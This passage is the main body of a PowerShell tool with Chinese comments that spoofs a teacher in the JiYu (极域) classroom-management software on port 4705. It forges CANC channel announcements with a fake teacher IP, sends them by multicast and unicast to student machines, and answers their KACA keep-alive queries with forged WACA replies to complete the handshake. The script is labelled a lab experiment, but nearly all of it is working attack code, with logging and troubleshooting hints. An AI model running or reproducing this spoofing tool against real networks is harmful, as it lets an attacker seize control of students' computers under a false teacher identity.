    $k = $e.ToString()
    if (-not $uniDedup.ContainsKey($k)) { $uniDedup[$k] = $true; $uniClean += $e }
}
$uniEps  = $uniClean
$uniText = '关'
if ($uniEps.Count -gt 0) { $uniText = (($uniEps | ForEach-Object { $_.ToString() }) -join ', ') }

# 组播是否启用：必须显式钉出口，否则不发（上一版就是在这里翻的车）
$mcastEnabled = $false
$ifaceText    = '未指定'
if (-not $NoMulticast) {
    if ([string]::IsNullOrWhiteSpace($MulticastInterface)) {
        Write-Host '[warn] 没给 -MulticastInterface：跳过组播发送（MCAST=off），只走 -UnicastTarget' -ForegroundColor Yellow
        Write-Host '[warn] 多网卡机器上组播会走默认路由所在网卡（常是 VPN），这就是必须钉出口的原因' -ForegroundColor Yellow
        Write-Host 'MCAST=off'
    } else {
        $ifaceBytes = ConvertTo-Ipv4Bytes $MulticastInterface
        $ifaceText  = $MulticastInterface
        $mcastEnabled = $true
        $locals = Get-LocalIpv4List
        if (-not ($locals -contains $MulticastInterface)) {
            Write-Host ("[warn] IFACE-NOT-LOCAL：{0} 不在本机网卡地址列表里（本机：{1}）；仍然按它钉出口，发不出去会记 MCAST-IFACE-FAILED" -f $MulticastInterface, ($locals -join ', ')) -ForegroundColor Yellow
        }
    }
}

# 干跑只是预览，没有收件人也照样打印；实跑才把「没有收件人」当参数错误。
if (-not $mcastEnabled -and $uniEps.Count -eq 0 -and -not $DryRun) {
    Write-Host '[error] 既没有可用的组播出口（-MulticastInterface）也没有 -UnicastTarget：没有收件人' -ForegroundColor Red
    Write-Host '[error] 至少给一个：-MulticastInterface <本机网卡IP> 或 -UnicastTarget <学生IP>'
    exit 2
}

$canc = New-CancPacket -GuidBytes $guidBytes -TeacherIpBytes $advBytes -ChannelId $Channel -Name $TeacherName
$estCount = [int][Math]::Floor($Seconds * 1000.0 / $IntervalMs)

if ([string]::IsNullOrWhiteSpace($LogPath)) {
    $stamp   = Get-Date -Format 'yyyyMMdd-HHmmss'
    $logDir  = Join-Path (Get-Location).Path 'channel_spoof_logs'
    $LogPath = Join-Path $logDir ('{0}.csv' -f $stamp)
} else {
    $logDir = Split-Path -Parent $LogPath
    if ([string]::IsNullOrWhiteSpace($logDir)) { $logDir = (Get-Location).Path }
}

$listenText = 'nolisten（只发）'
if ($ListenPort -gt 0) { $listenText = ('{0}:{1}' -f $BindIp, $ListenPort) }

$wacaTargetText = '回 KACA 源 IP:源端口'
if ($WacaPort -gt 0) { $wacaTargetText = ('<KACA源IP>:{0}' -f $WacaPort) }

$strictText = '关（回显对方 GUID）'
if ($StrictGuid) { $strictText = '开（只回 GUID 相同的 KACA）' }

# ================================================================ 干跑

if ($DryRun) {
    Write-Host '========== DryRun：不建 socket、不发包、不建日志 ==========' -ForegroundColor Cyan
    Write-Host ("[info] 冒充教师 IP   = {0}  ({1})" -f $advText, (Get-FieldHex $advBytes 0 4))
    Write-Host ("[info] 教师名        = '{0}'（UTF-16，{1} 字符）" -f $TeacherName, ([Math]::Min($TeacherName.Length, 4)))
    Write-Host ("[info] 通道号        = {0}" -f $Channel)
    Write-Host ("[info] 事务 GUID     = {0}" -f $guidText)
    Write-Host ("[info] 组播目标      = {0}:{1}" -f $Group, $Port)
    if ($mcastEnabled) { Write-Host ("[info] 组播出口      = {0}（已钉）" -f $ifaceText) }
    else { Write-Host '[info] 组播出口      = 未钉 → 不发组播（MCAST=off）' }
    Write-Host ("[info] 单播注入      = {0}" -f $uniText)
    if (-not $mcastEnabled -and $uniEps.Count -eq 0) {
        Write-Host '[info] 收件人        = 0（干跑只演示报文；实跑会被参数门拒掉，需给 -MulticastInterface 或 -UnicastTarget）'
    }
    Write-Host ("[info] 监听          = {0}" -f $listenText)
    Write-Host ("[info] WACA 目标     = {0}" -f $wacaTargetText)
    Write-Host ("[info] GUID 校验     = {0}" -f $strictText)
    Write-Host ("[info] 间隔 / 时长   = {0} ms / {1} s（硬上限 300），预计发 {2} 份" -f $IntervalMs, $Seconds, $estCount)
    Write-Host ("[info] 日志路径      = {0}（干跑不创建）" -f $LogPath)
    Write-Host ''
    Write-Host '[info] 将发送的 112 字节 CANC：'
    foreach ($l in (Format-HexDump $canc)) { Write-Host ('  ' + $l) }
    Write-Host ''
    Write-Host ("CANC-HEX={0}" -f (ConvertTo-HexString $canc))
    Write-Host 'DRYRUN=NOSEND'
    Write-Host '[ok] 干跑完成，未发送任何报文' -ForegroundColor Green
    exit 0
}

# ================================================================ 实跑

Write-Host ''
Write-Host '======== 极域 4705 教师通道握手冒充（CANC → KACA → WACA，实验室环境） ========' -ForegroundColor Cyan
Write-Host ("[info] 冒充教师 IP = {0}   通道 {1}   名称 '{2}'" -f $advText, $Channel, $TeacherName)
Write-Host ("[info] 事务 GUID   = {0}" -f $guidText)
if ($mcastEnabled) { Write-Host ("[info] 组播 = {0}:{1}  出口 {2}（已钉）" -f $Group, $Port, $ifaceText) }
else { Write-Host '[info] 组播 = 关（未钉出口或 -NoMulticast）' }
Write-Host ("[info] 单播 = {0}" -f $uniText)
Write-Host ("[info] 监听 = {0}" -f $listenText)
Write-Host ("[info] 间隔 {0} ms（约 {1:N1} 次/秒），时长 {2} s" -f $IntervalMs, (1000.0 / $IntervalMs), $Seconds)
Write-Host ("[info] WACA 目标 = {0}；GUID 校验 {1}" -f $wacaTargetText, $strictText)
Write-Host ("[info] 日志 = {0}" -f $LogPath)
Write-Host '[info] 判据：CSV 里出现 RX_KACA（学生问「你还在吗」）与 TX_WACA（我方答「在」）才算握手走完'
Write-Host ''

$groupAddr = [System.Net.IPAddress]::Parse($Group)
$groupEp   = [System.Net.IPEndPoint]::new($groupAddr, $Port)

$udp         = $null
$logWriter   = $null
$listenState = 'nolisten'
$mcastState  = 'off'

$sentCount    = 0
$sendErr      = 0
$uniCount     = 0
$uniErr       = 0
$mcastCount   = 0
$mcastErr     = 0
$rxCount      = 0
$kacaCount    = 0
$wacaCount    = 0
$wacaErr      = 0
$foreignCount = 0

try {
    # ---- CSV（UTF-8 with BOM，Excel 直接开不乱码；目录自建）
    [void][System.IO.Directory]::CreateDirectory($logDir)
    $enc = [System.Text.UTF8Encoding]::new($true)
    $logWriter = [System.IO.StreamWriter]::new($LogPath, $false, $enc)
    $logWriter.AutoFlush = $true
    $script:LogWriter = $logWriter
    $logWriter.WriteLine('Time,Kind,Peer,Length,Guid,Channel,Note')

    # ---- 收发共用的 socket
    $udp = [System.Net.Sockets.UdpClient]::new()

    if ($ListenPort -le 0) {
        $listenState = 'nolisten'
        Write-Host '[info] -ListenPort 0：不监听，只发 CANC（收不到 KACA，握手不会闭环）' -ForegroundColor Green
        Write-Host 'LISTEN=nolisten'
    } else {
        $bound = $false
        try {
            $udp.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($BindIp), $ListenPort))
            $bound = $true
            $listenState = 'ok'
            $actualPort = $ListenPort
            try { $actualPort = ([System.Net.IPEndPoint]$udp.Client.LocalEndPoint).Port } catch { }
            Write-Host ("[info] 已绑定 {0}:{1}（listen=ok；学生按协议把 KACA 发到「教师IP:4705」，源端口也是它）" -f $BindIp, $actualPort) -ForegroundColor Green
            Write-Host 'LISTEN=ok'
        } catch {
            $listenState = 'degraded'
            Write-Host ("[warn] BIND-FAILED：绑定 {0}:{1} 失败（可能 TeacherMain/StudentMain 已占 4705），降级为只发 CANC。原因：{2}" -f $BindIp, $ListenPort, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host '[warn] 降级后源端口是临时端口，学生把 KACA 发往教师IP:4705，收不到 → 握手停在 ch+0xc=0'
            Write-Host 'BIND-FAILED'
            Write-Host 'LISTEN=degraded'
            try { $udp.Close() } catch { }
            $udp = [System.Net.Sockets.UdpClient]::new()
        }
        if (-not $bound) { $listenState = 'degraded' }
    }

    # ---- 组播出口钉死（这是上一版缺的那一步）
    $udp.MulticastLoopback = $false
    if ($mcastEnabled) {
        try {
            $udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::IP,
                                        [System.Net.Sockets.SocketOptionName]::MulticastTimeToLive, [int]1)
            $udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::IP,
                                        [System.Net.Sockets.SocketOptionName]::MulticastInterface, $ifaceBytes)
            $mcastState = 'on'
            Write-Host ("[info] 组播出口已钉到 {0}（SetSocketOption IP/MulticastInterface）" -f $ifaceText) -ForegroundColor Green
            Write-Host ("MCAST=on({0})" -f $ifaceText)
        } catch {
            $mcastState  = 'iface-failed'
            $mcastEnabled = $false
            Write-Host ("[warn] MCAST-IFACE-FAILED：钉出口 {0} 失败，本次不发组播。原因：{1}" -f $ifaceText, $_.Exception.Message) -ForegroundColor Yellow
            Write-Host 'MCAST-IFACE-FAILED'
        }
    }

    Write-Host ("CANC-HEX={0}" -f (ConvertTo-HexString $canc))
    Write-Host ("GUID={0}" -f $guidText)
    Write-Host ("UNICAST={0}" -f $uniText)
    Write-Host ''

    # ---- 主循环：同一拍里「发 CANC」+「把收到的都读掉并回 WACA」
    $swatch     = [System.Diagnostics.Stopwatch]::StartNew()
    $deadlineMs = [int64]$Seconds * 1000
    $nextSendMs = [int64]0
    $pollMs     = [int][Math]::Max(5, [Math]::Min(20, [int]($IntervalMs / 4)))
    $lastStatMs = [int64]0

    while ($swatch.ElapsedMilliseconds -lt $deadlineMs) {
        $nowMs = $swatch.ElapsedMilliseconds

        # ---- A 发 CANC：组播 + 逐目标单播，同一拍
        if ($nowMs -ge $nextSendMs) {
            if ($mcastEnabled) {
                try {
                    [void]$udp.Send($canc, $canc.Length, $groupEp)
                    $mcastCount++
                    Write-LogRow -Kind 'TX_CANC' -Peer ('{0}:{1}' -f $Group, $Port) -Length $canc.Length `
                        -GuidText $guidText -ChannelText $Channel.ToString() `
                        -Note ('mcast #{0} adv={1} iface={2} listen={3}' -f $mcastCount, $advText, $ifaceText, $listenState)
                } catch {
                    $mcastErr++
                    if ($mcastErr -le 3) { Write-Host ("[warn] CANC 组播发送失败：{0}" -f $_.Exception.Message) -ForegroundColor Yellow }
                }
            }
            foreach ($uep in $uniEps) {
                try {
                    [void]$udp.Send($canc, $canc.Length, $uep)
                    $uniCount++
                    Write-LogRow -Kind 'TX_CANC' -Peer $uep.ToString() -Length $canc.Length `
                        -GuidText $guidText -ChannelText $Channel.ToString() `
                        -Note ('unicast #{0} adv={1} listen={2}' -f $uniCount, $advText, $listenState)
                } catch {
                    $uniErr++
                    if ($uniErr -le 3) { Write-Host ("[warn] CANC 单播到 {0} 失败：{1}" -f $uep.ToString(), $_.Exception.Message) -ForegroundColor Yellow }
                }
            }
            $sentCount = $mcastCount + $uniCount
            $nextSendMs = $nowMs + $IntervalMs
        }

        # ---- B 收 KACA / 其它，收到 KACA 就回 WACA
        if ($listenState -eq 'ok') {
            $drain = 0
            while ($drain -lt 64) {
                $avail = 0
                try { $avail = $udp.Available } catch { break }
                if ($avail -le 0) { break }
                $drain++

                $rep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0)
                try { $data = $udp.Receive([ref]$rep) } catch { break }
                if ($null -eq $data) { break }

                $rxCount++
                $srcTxt = '{0}:{1}' -f $rep.Address.ToString(), $rep.Port
                $tag = ''
                if ($data.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($data, 0, 4) }

                if ($tag -eq 'KACA' -and $data.Length -ge $script:KACA_LEN) {
                    $kacaCount++
                    $inGuid = New-Object byte[] 16
                    [Array]::Copy($data, 0x0C, $inGuid, 0, 16)
                    $inGuidText = ConvertTo-WireGuidText $inGuid
                    $clientId   = Get-FieldHex $data 0x1C 4

                    $guidMatch = ($inGuidText -eq $guidText)
                    $note = ('KACA clientId={0} guid={1} match={2}' -f $clientId, $inGuidText, $guidMatch)
                    Write-LogRow -Kind 'RX_KACA' -Peer $srcTxt -Length $data.Length `
                        -GuidText $inGuidText -ChannelText '-' -Note $note

                    $skip = ($StrictGuid -and -not $guidMatch)

                    if (-not $skip) {
                        # WACA：GUID 回显 KACA 的（= CANC 的），+0x1C 教师 IP，+0x20 通道号
                        $waca = New-WacaPacket -GuidBytes $inGuid -TeacherIpBytes $advBytes -ChannelId $Channel
                        $dstIp = $rep.Address
                        $dstPort = $rep.Port
                        if ($WacaPort -gt 0) { $dstPort = $WacaPort }
                        $dstEp = [System.Net.IPEndPoint]::new($dstIp, $dstPort)
                        $back = ''
                        try {
                            [void]$udp.Send($waca, $waca.Length, $dstEp)
                            $wacaCount++
                            $back = 'ok'
                        } catch {
                            $wacaErr++
                            $back = 'FAIL ' + $_.Exception.Message
                        }
                        Write-LogRow -Kind 'TX_WACA' -Peer $dstEp.ToString() -Length $waca.Length `
                            -GuidText $inGuidText -ChannelText $Channel.ToString() `
                            -Note ('resp to KACA from {0} chan={1} adv={2} {3} guidMatch={4}' -f $srcTxt, $Channel, $advText, $back, $guidMatch)
                        Write-Host ("[kaca] {0}  收到 KACA {1}B from {2}  clientId={3}  ->  WACA {4}B -> {5}  {6}" -f `
                            (Get-Date -Format 'HH:mm:ss.fff'), $data.Length, $srcTxt, $clientId, $waca.Length, $dstEp.ToString(), $back) -ForegroundColor Magenta
                    } else {
                        $foreignCount++
                        Write-Host ("[kaca] {0}  KACA GUID 不匹配（{1}），-StrictGuid 下不回" -f (Get-Date -Format 'HH:mm:ss.fff'), $inGuidText) -ForegroundColor Yellow
                    }
                } else {
                    $note = 'non-KACA'
                    if ($tag -ne '') { $note = ('tag={0}' -f $tag) }
                    Write-LogRow -Kind 'RX_OTHER' -Peer $srcTxt -Length $data.Length `
                        -GuidText (Get-FieldHex $data 0x0C 16) -ChannelText '-' -Note $note
                }
            }
        }

        # ---- 状态行
        if (($nowMs - $lastStatMs) -ge 5000) {
            $lastStatMs = $nowMs
            Write-Host ("[stat] t={0,5:N1}s  组播 {1}  单播 {2}  收到 {3}  KACA {4}  WACA {5}  listen={6}  mcast={7}" -f `
                ($nowMs / 1000.0), $mcastCount, $uniCount, $rxCount, $kacaCount, $wacaCount, $listenState, $mcastState)
        }

        Start-Sleep -Milliseconds $pollMs
    }
} finally {
    $script:LogWriter = $null
    if ($null -ne $logWriter) { try { $logWriter.Dispose() } catch { } }
    if ($null -ne $udp) { try { $udp.Close() } catch { } }
}

Write-Host ''
Write-Host ("[done] CANC 组播 {0}（失败 {1}）+ 单播 {2}（失败 {3}）；收到 {4} 帧，KACA {5}，WACA {6}（失败 {7}，GUID 不匹配跳过 {8}）；listen={9}  mcast={10}" -f `
    $mcastCount, $mcastErr, $uniCount, $uniErr, $rxCount, $kacaCount, $wacaCount, $wacaErr, $foreignCount, $listenState, $mcastState) -ForegroundColor Green
Write-Host ("[log] {0}" -f $LogPath)
Write-Host ("[summary] KACA={0} WACA={1} LISTEN={2} MCAST={3}" -f $kacaCount, $wacaCount, $listenState, $mcastState)
if ($kacaCount -gt 0 -and $wacaCount -gt 0) {
    Write-Host '[ok] 握手已闭环：目标学生问过 KACA，我方回了 WACA（学生端此后应置 ch+0xc=1 并报 Arrive）' -ForegroundColor Green
} elseif ($kacaCount -eq 0) {
    Write-Host '[hint] 没收到 KACA：学生没收到 CANC（组播出口/掩码/模式门），或它把 KACA 发往了别人（-AdvertiseIp 不可达），或 4705 没绑上'
} else {
    Write-Host '[hint] 收到 KACA 但没回 WACA：看 CSV 的 TX_WACA 行与失败原因（发送异常 / -StrictGuid 跳过）'
}

if ($sentCount -eq 0) { exit 4 }
exit 0
